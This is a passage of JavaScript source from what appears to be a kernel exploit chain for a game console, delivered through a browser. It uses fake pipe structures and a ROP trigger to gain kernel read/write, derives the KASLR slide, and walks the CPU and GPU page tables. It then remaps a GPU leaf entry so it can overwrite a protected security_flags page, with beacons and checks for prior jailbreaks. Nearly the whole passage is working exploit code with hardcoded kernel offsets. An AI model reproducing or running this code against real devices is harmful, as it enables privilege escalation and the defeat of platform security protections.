seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GetUid = stage_view.getUint32(RESULT_OFF, true);
p12_frame(25, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GetEuid = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fd-root-check', `getuid=0x${hex32(p12GetUid)}|geteuid=0x${hex32(p12GetEuid)}|k1=${k1Count}`);
p12fdSpin(150);
// jitshm unlock test after full credential patch: syscalls 533 jitshm_create / 534 jitshm_alias
p12_frame(533, 0, 0x4000, 7, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12JxCreate = stage_view.getInt32(RESULT_OFF, true);
probePost('p12fd-jitshm533', `fd=0x${hex32(p12JxCreate)}|signed=${p12JxCreate}|k1=${k1Count}`);
p12fdSpin(150);
const p12JxAliasArg = p12JxCreate >= 0 ? p12JxCreate : 0;
p12_frame(534, p12JxAliasArg, 3, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12JxAlias = stage_view.getInt32(RESULT_OFF, true);
probePost('p12fd-jitshm534', `alias=0x${hex32(p12JxAlias)}|signed=${p12JxAlias}|execFd=0x${hex32(p12JxCreate)}|k1=${k1Count}`);
p12fdSpin(150);

// Stage 4 (read-only): dump proc+0x40 (p_ucred/p_fd) and our own filedesc via extra payloads
// appended to the real pipe buffer (buf+0x400, buf+0x800). No trigger inside this builder.
const p12fdBuildFake = (off, bufOff, target, len) => {
  const pipe = off + 0x200;
  const pipeAddr = p12fdPipeBuf + BigInt(bufOff) + 0x200n;
  for (let i = 0; i < 0x400; i++) stage_raw[off + i] = 0;
  stage_write64(stage_view, off + 0x00, pipeAddr);
  stage_write64(stage_view, off + 0x08, p12fdPipeOps);
  stage_write64(stage_view, off + 0x10, p12fdFcred);
  stage_view.setUint32(off + 0x20, 3, true);
  stage_view.setUint32(off + 0x24, 3, true);
  stage_view.setUint32(off + 0x28, 1, true);
  stage_view.setUint32(pipe + 0x00, len, true);
  stage_view.setUint32(pipe + 0x04, len, true);
  stage_view.setUint32(pipe + 0x08, 0, true);
  stage_view.setUint32(pipe + 0x0C, 0x4000, true);
  stage_write64(stage_view, pipe + 0x10, target);
  stage_write64(stage_view, pipe + 0xE0, pipeAddr);
  stage_write64(stage_view, pipe + 0xE8, p12fdPipePair);
  stage_view.setUint32(pipe + 0xF0, 0, true);
  stage_view.setUint32(pipe + 0xF8, 1, true);
};
const p12fdReadQ = (off) => BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
const p12FdOk = (p) => ((p >> 48n) === 0xffffn) && ((p & 7n) === 0n);
// Payload 2 = reusable data pipe B (fake file buf+0x400, fake pipe buf+0x600).
// Payload 3 = reusable control pipe C (fake file buf+0x800, fake pipe buf+0xA00; its buffer points to B header buf+0x600).
// C can rewrite B's cnt/in/out/size/buffer header repeatedly (alternate write/read C), giving reusable kernel read/write via B.
// No dup: hitFd is switched between C and B via p12fdWriteEntry, avoiding a leftover fake-file fd on page close.
p12fdBuildFake(0x11000, 0x400, p12fdFcred, 0);
p12_frame(4, p12fdPWfd, stage.backing + 0x11000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12RtWrB = stage_view.getUint32(RESULT_OFF, true);
p12fdBuildFake(0x11500, 0x800, p12fdPipeBuf + 0x600n, 0);
p12_frame(4, p12fdPWfd, stage.backing + 0x11500, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12RtWrC = stage_view.getUint32(RESULT_OFF, true);
probePost('p12rt-setup', `wrB=0x${hex32(p12RtWrB)}|wrC=0x${hex32(p12RtWrC)}|b=0x${(p12fdPipeBuf + 0x400n).toString(16)}|c=0x${(p12fdPipeBuf + 0x800n).toString(16)}|k1=${k1Count}`);
if (p12RtWrB !== 0x400 || p12RtWrC !== 0x400) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict(`P12RT_SETUP_FAIL|wrB=0x${hex32(p12RtWrB)}|wrC=0x${hex32(p12RtWrC)}`, 'fail');
  return;
}
// KASLR slide from leaked pipeops; read full security_flags page into GPU source page p12_src_va (READ-ONLY read; modifications happen in user copy)
const p12Kslide = p12fdPipeOps - 0xffffffff8277f7d0n;
const p12SfAddr = 0xffffffff81c94064n + p12Kslide;
const p12SfPageBase = p12SfAddr & ~0xfffn;
const p12SfPageOff = Number(p12SfAddr & 0xfffn);
p12fdBuildFake(0x11800, 0xc00, p12SfPageBase, 0x1000);
p12_frame(4, p12fdPWfd, stage.backing + 0x11800, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12SfWr = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0xc00n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, p12_src_va, 0x1000);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12SfRd = stage_view.getUint32(RESULT_OFF, true);
const p12SfFlags = p12fdReadQ(p12_src_off + p12SfPageOff);
const p12SfTarget = p12fdReadQ(p12_src_off + p12SfPageOff + 8);
const p12SfQa = p12fdReadQ(p12_src_off + p12SfPageOff + 0x24);
const p12SfUtoken = p12fdReadQ(p12_src_off + p12SfPageOff + 0x88);
probePost('p12fd-secflags', `slide=0x${p12Kslide.toString(16)}|addr=0x${p12SfAddr.toString(16)}|pageOff=0x${p12SfPageOff.toString(16)}|wr=0x${hex32(p12SfWr)}|rd=0x${hex32(p12SfRd)}|flags=0x${p12SfFlags.toString(16)}|target=0x${p12SfTarget.toString(16)}|qa=0x${p12SfQa.toString(16)}|utoken=0x${p12SfUtoken.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// --- Already-jailbroken short-circuit (detect a prior successful run this boot) ---
// security_flags is a persistent kernel global. A successful run sets flags|=0x14,
// the target nibble to 0x8200, +0x24 to 0x10300 and +0x88 to 0x100000000. If all four
// are already set there has been no reboot since the last jailbreak, so skip the kernel
// write and the ELF reload and just report done. The p12fd-jb-check beacon logs the raw
// values every run so the signature can be re-tuned against a clean vs jailbroken boot.
const p12AlreadyJb =
  (p12SfFlags & 0x14n) === 0x14n &&
  (p12SfTarget & 0xff00n) === 0x8200n &&
  p12SfQa === 0x10300n &&
  p12SfUtoken === 0x100000000n;
probePost('p12fd-jb-check', `already=${p12AlreadyJb ? 1 : 0}|flags=0x${p12SfFlags.toString(16)}|target=0x${p12SfTarget.toString(16)}|qa=0x${p12SfQa.toString(16)}|utoken=0x${p12SfUtoken.toString(16)}|k1=${k1Count}`);
if (p12AlreadyJb) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict('ALREADY_JAILBROKEN|secflags-preset', 'pass');
  return;
}

// Patch the GPU source copy with MotoSquid-style flag values (no CPU write to the protected kernel page)
stage_write64(stage_view, p12_src_off + p12SfPageOff, p12SfFlags | 0x14n);
stage_write64(stage_view, p12_src_off + p12SfPageOff + 8, (p12SfTarget & ~0xff00n) | 0x8200n);
stage_write64(stage_view, p12_src_off + p12SfPageOff + 0x24, 0x0000000000010300n);
stage_write64(stage_view, p12_src_off + p12SfPageOff + 0x88, 0x0000000100000000n);
// payload 5: proc+0x200 -> vmspace pointer (8 bytes)
p12fdBuildFake(0x11c00, 0x1000, p12fdProc + 0x200n, 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x11c00, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12VmWr1 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x1000n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12d00, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12VmRd1 = stage_view.getUint32(RESULT_OFF, true);
const p12Vspace = p12fdReadQ(0x12d00);
probePost('p12fd-vmspace-ptr', `wr=0x${hex32(p12VmWr1)}|rd=0x${hex32(p12VmRd1)}|vmspace=0x${p12Vspace.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
if (!p12FdOk(p12Vspace)) {
  if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
  verdict(`P12FD_VMSPACE_FAIL|vmspace=0x${p12Vspace.toString(16)}`, 'fail');
  return;
}
// payload 6: vmspace first 0x340 bytes (embedded vm_pmap@0x2E8: pm_pml4@0x308, pm_cr3@0x310)
p12fdBuildFake(0x12000, 0x1400, p12Vspace, 0x340);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12VmWr2 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x1400n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12e00, 0x340);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12VmRd2 = stage_view.getUint32(RESULT_OFF, true);
const p12PmapField = p12fdReadQ(0x12e00 + 0x2e8);
const p12VmidA = stage_view.getUint32(0x12e00 + 0x1ec, true);
const p12VmidB = stage_view.getUint32(0x12e00 + 0x1fc, true);
const p12PmPml4 = p12fdReadQ(0x12e00 + 0x308);
const p12PmCr3 = p12fdReadQ(0x12e00 + 0x310);
const p12DmapBase = p12PmPml4 - p12PmCr3;
probePost('p12fd-vmspace-dump', `wr=0x${hex32(p12VmWr2)}|rd=0x${hex32(p12VmRd2)}|pmapField=0x${p12PmapField.toString(16)}|vmidA=0x${hex32(p12VmidA)}|vmidB=0x${hex32(p12VmidB)}|pml4=0x${p12PmPml4.toString(16)}|cr3=0x${p12PmCr3.toString(16)}|dmap=0x${p12DmapBase.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// CPU page-table walk for security_flags VA -> physical frame (4KB leaf; also compute 2MB-leaf fallback)
const P12_PTE_ADDR_MASK = 0x000ffffffffff000n;
const P12_PTE_2M_MASK = 0x000fffffffe00000n;
const p12Va = p12SfAddr;
const p12Idx4 = Number((p12Va >> 39n) & 0x1ffn);
const p12Idx3 = Number((p12Va >> 30n) & 0x1ffn);
const p12Idx2 = Number((p12Va >> 21n) & 0x1ffn);
const p12Idx1 = Number((p12Va >> 12n) & 0x1ffn);
// payload 7: PML4 entry
p12fdBuildFake(0x12000, 0x1800, p12PmPml4 + BigInt(p12Idx4 * 8), 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtWr1 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x1800n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtRd1 = stage_view.getUint32(RESULT_OFF, true);
const p12E4 = p12fdReadQ(0x13000);
const p12Pa3 = p12E4 & P12_PTE_ADDR_MASK;
probePost('p12fd-pt-e4', `idx=${p12Idx4}|wr=0x${hex32(p12PtWr1)}|rd=0x${hex32(p12PtRd1)}|e=0x${p12E4.toString(16)}|next=0x${p12Pa3.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 8: PDPT entry
p12fdBuildFake(0x12000, 0x1c00, p12DmapBase + p12Pa3 + BigInt(p12Idx3 * 8), 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtWr2 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x1c00n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtRd2 = stage_view.getUint32(RESULT_OFF, true);
const p12E3 = p12fdReadQ(0x13000);
const p12Pa2 = p12E3 & P12_PTE_ADDR_MASK;
probePost('p12fd-pt-e3', `idx=${p12Idx3}|wr=0x${hex32(p12PtWr2)}|rd=0x${hex32(p12PtRd2)}|e=0x${p12E3.toString(16)}|next=0x${p12Pa2.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 9: PD entry
p12fdBuildFake(0x12000, 0x2000, p12DmapBase + p12Pa2 + BigInt(p12Idx2 * 8), 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtWr3 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x2000n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtRd3 = stage_view.getUint32(RESULT_OFF, true);
const p12E2 = p12fdReadQ(0x13000);
const p12Ps2m = (p12E2 & 0x80n) !== 0n;
const p12Pa1 = p12Ps2m ? (p12E2 & P12_PTE_2M_MASK) : (p12E2 & P12_PTE_ADDR_MASK);
probePost('p12fd-pt-e2', `idx=${p12Idx2}|wr=0x${hex32(p12PtWr3)}|rd=0x${hex32(p12PtRd3)}|e=0x${p12E2.toString(16)}|ps2m=${p12Ps2m ? 1 : 0}|next=0x${p12Pa1.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 10: PT entry (reads within the 2MB page as a safe fallback if PS=1)
p12fdBuildFake(0x12000, 0x2400, p12DmapBase + p12Pa1 + BigInt(p12Idx1 * 8), 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtWr4 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x2400n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12PtRd4 = stage_view.getUint32(RESULT_OFF, true);
const p12E1 = p12fdReadQ(0x13000);
const p12Phys4k = (p12E1 & P12_PTE_ADDR_MASK) | (p12Va & 0xfffn);
const p12Phys2m = (p12E2 & P12_PTE_2M_MASK) | (p12Va & 0x1fffffn);
const p12SecPhys = p12Ps2m ? p12Phys2m : p12Phys4k;
probePost('p12fd-pt-leaf', `idx=${p12Idx1}|wr=0x${hex32(p12PtWr4)}|rd=0x${hex32(p12PtRd4)}|e1=0x${p12E1.toString(16)}|ps2m=${p12Ps2m ? 1 : 0}|phys=0x${p12SecPhys.toString(16)}|page=0x${(p12SecPhys & ~0xfffn).toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 11: candidate gvmspace[vmid=6] record at 14.00 static 0xffffffff83dea570 + slide + 6*0x100
const p12GvmBase = 0xffffffff83dea570n + p12Kslide;
const p12GvmRec = p12GvmBase + 6n * 0x100n;
p12fdBuildFake(0x12000, 0x2800, p12GvmRec, 0x100);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GvmWr = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x2800n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 0x100);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GvmRd = stage_view.getUint32(RESULT_OFF, true);
const p12GvmQ0 = p12fdReadQ(0x13000);
const p12GvmQ38 = p12fdReadQ(0x13000 + 0x38);
probePost('p12fd-gvm-cand', `base=0x${p12GvmBase.toString(16)}|rec=0x${p12GvmRec.toString(16)}|wr=0x${hex32(p12GvmWr)}|rd=0x${hex32(p12GvmRd)}|q0=0x${p12GvmQ0.toString(16)}|q38=0x${p12GvmQ38.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// map a fresh GPU-visible page at a fixed 64KB-aligned VA in its own 64KB chunk (avoids warm-TLB sharing with source/command pages)
const p12CopyMapVa = 0x640000000;
p12_frame(477, p12CopyMapVa, 0x4000, 0x33, 0x11, p12_shm_fd, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12CopyMapRes = p12fdReadQ(RESULT_OFF);
probePost('p12fd-gpu-copymap', `res=0x${p12CopyMapRes.toString(16)}|want=0x${p12CopyMapVa.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// GPU vmid page-table walk for COPY_VA = fresh 64KB-chunk mapping + 0x2000
const P12_GPU_PTR_MASK = 0x0000ffffffffffc0n;
const P12_GPU_LEAF_MASK = 0x0000000ffffff000n;
const p12CopyVa = p12CopyMapVa + 0x2000;
const p12GpuIdx39 = Number((BigInt(p12CopyVa) >> 39n) & 0x1ffn);
const p12GpuIdx30 = Number((BigInt(p12CopyVa) >> 30n) & 0x1ffn);
const p12GpuIdx21 = Number((BigInt(p12CopyVa) >> 21n) & 0x1ffn);
const p12GpuIdx8k = Number((BigInt(p12CopyVa) >> 13n) & 0xffn);
// payload 12: vmid root table entry
p12fdBuildFake(0x12000, 0x2c00, p12GvmQ38 + BigInt(p12GpuIdx39 * 8), 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwWr1 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x2c00n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwRd1 = stage_view.getUint32(RESULT_OFF, true);
const p12GpuE39 = p12fdReadQ(0x13000);
const p12GpuP30 = p12GpuE39 & P12_GPU_PTR_MASK;
probePost('p12fd-gpuw-e39', `va=0x${p12CopyVa.toString(16)}|idx=${p12GpuIdx39}|wr=0x${hex32(p12GwWr1)}|rd=0x${hex32(p12GwRd1)}|e=0x${p12GpuE39.toString(16)}|next=0x${p12GpuP30.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 13: vmid level-2 entry
p12fdBuildFake(0x12000, 0x3000, p12DmapBase + p12GpuP30 + BigInt(p12GpuIdx30 * 8), 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwWr2 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x3000n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwRd2 = stage_view.getUint32(RESULT_OFF, true);
const p12GpuE30 = p12fdReadQ(0x13000);
const p12GpuP21 = p12GpuE30 & P12_GPU_PTR_MASK;
probePost('p12fd-gpuw-e30', `idx=${p12GpuIdx30}|wr=0x${hex32(p12GwWr2)}|rd=0x${hex32(p12GwRd2)}|e=0x${p12GpuE30.toString(16)}|next=0x${p12GpuP21.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 14: vmid level-3 entry
p12fdBuildFake(0x12000, 0x3400, p12DmapBase + p12GpuP21 + BigInt(p12GpuIdx21 * 8), 8);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwWr3 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x3400n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwRd3 = stage_view.getUint32(RESULT_OFF, true);
const p12GpuE21 = p12fdReadQ(0x13000);
const p12GpuLeafTbl = p12GpuE21 & P12_GPU_PTR_MASK;
probePost('p12fd-gpuw-e21', `idx=${p12GpuIdx21}|wr=0x${hex32(p12GwWr3)}|rd=0x${hex32(p12GwRd3)}|e=0x${p12GpuE21.toString(16)}|next=0x${p12GpuLeafTbl.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 15: read leaf table block (64KB-leaf region at +0, 8KB-leaf region at +0x800)
const p12GpuLeafTblVa = p12DmapBase + p12GpuLeafTbl;
const p12GpuIdx64k = Number((BigInt(p12CopyVa) >> 16n) & 0x1fn);
const p12GpuLeafAddr = p12GpuLeafTblVa + 0x800n + BigInt(p12GpuIdx8k * 8);
p12fdBuildFake(0x12000, 0x3800, p12GpuLeafTblVa, 0x1000);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwWr4 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x3800n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x13000, 0x1000);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GwRd4 = stage_view.getUint32(RESULT_OFF, true);
const p12GpuLeaf64 = p12fdReadQ(0x13000 + p12GpuIdx64k * 8);
const p12GpuLeaf = p12fdReadQ(0x13000 + 0x800 + p12GpuIdx8k * 8);
const p12SPhysMasked = p12SecPhys & P12_GPU_LEAF_MASK;
const p12GpuNewLeaf = (p12GpuLeaf & (0xffffffffffffffffn ^ P12_GPU_LEAF_MASK)) | p12SPhysMasked;
probePost('p12fd-gpuw-leaf', `idx64k=${p12GpuIdx64k}|leaf64=0x${p12GpuLeaf64.toString(16)}|idx8k=${p12GpuIdx8k}|wr=0x${hex32(p12GwWr4)}|rd=0x${hex32(p12GwRd4)}|leafAddr=0x${p12GpuLeafAddr.toString(16)}|leaf=0x${p12GpuLeaf.toString(16)}|sPhys=0x${p12SPhysMasked.toString(16)}|newLeaf=0x${p12GpuNewLeaf.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// payload 16: write-mode fake pipe targeting the GPU 8KB leaf at p12GpuLeafAddr (buf+0x3C00)
p12fdBuildFake(0x12000, 0x3c00, p12GpuLeafAddr, 0);
p12_frame(4, p12fdPWfd, stage.backing + 0x12000, 0x400);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GpPayloadWr = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x3c00n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12fd-gpu-write-prep', `payloadWr=0x${hex32(p12GpPayloadWr)}|leafAddr=0x${p12GpuLeafAddr.toString(16)}|old=0x${p12GpuLeaf.toString(16)}|new=0x${p12GpuNewLeaf.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// patch GPU leaf to point COPY_VA at security_flags physical page
stage_write64(stage_view, 0x13600, p12GpuNewLeaf);
stage_write64(stage_view, 0x13608, p12GpuLeaf);
p12_frame(4, p12fdHitFd, stage.backing + 0x13600, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GpLeafWr = stage_view.getUint32(RESULT_OFF, true);
